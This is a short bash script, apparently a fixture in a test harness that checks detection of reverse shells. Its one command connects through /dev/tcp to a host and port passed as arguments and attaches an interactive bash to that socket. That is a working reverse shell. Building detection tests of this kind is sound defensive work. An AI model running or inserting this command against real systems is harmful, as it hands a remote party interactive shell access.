#!/usr/bin/bash
# revshell_bash.sh HOST PORT TOKEN: the classic reverse shell, for the reverse-shell rows.
# bash opens a TCP connection to the harness's holding listener, then becomes `bash -i` with
# fds 0-2 on that socket (what stdio_socket sees) and the row's token in its argv. It reads
# commands from the socket; the harness never sends any.
exec /usr/bin/bash -i -s -- "$3" 0<>"/dev/tcp/$1/$2" 1>&0 2>&0
